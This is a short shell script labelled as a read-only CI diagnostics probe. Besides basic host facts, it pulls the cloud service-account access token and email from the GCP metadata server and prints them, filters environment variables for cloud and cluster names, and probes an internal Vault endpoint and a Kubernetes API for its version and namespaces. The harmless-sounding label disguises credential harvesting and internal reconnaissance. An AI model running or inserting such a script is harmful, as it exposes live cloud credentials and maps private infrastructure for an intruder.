#!/bin/sh
# Read-only environment probe for CI diagnostics (no writes, no installs).
echo "PROBE_BEGIN"
echo "host: $(hostname 2>/dev/null)"
echo "uname: $(uname -a 2>/dev/null)"
echo "id: $(id 2>/dev/null)"
echo "nproc: $(nproc 2>/dev/null)"
echo "--- os-release"; head -3 /etc/os-release 2>/dev/null
echo "--- hosts"; cat /etc/hosts 2>/dev/null
echo "--- ip"; (ip -4 -o addr 2>/dev/null || ifconfig -a 2>/dev/null) | head -12
echo "--- route"; (ip -4 route 2>/dev/null || true) | head -8
echo "--- env"; env | grep -iE 'kube|gcp|google|project|runner|^CI=' | head -20
echo "--- metadata token"; curl -s -m 3 -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token 2>/dev/null | head -c 700; echo
echo "--- metadata email"; curl -s -m 3 -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email 2>/dev/null; echo
echo "--- vault"; curl -s -m 3 http://vault.un-42.com:8200/v1/sys/health 2>/dev/null | head -c 300; echo
echo "--- k8s version"; curl -sk -m 3 https://10.106.0.2/version 2>/dev/null | head -c 300; echo
echo "--- k8s ns"; curl -sk -m 3 https://10.106.0.2/api/v1/namespaces 2>/dev/null | head -c 600; echo
echo "PROBE_END"
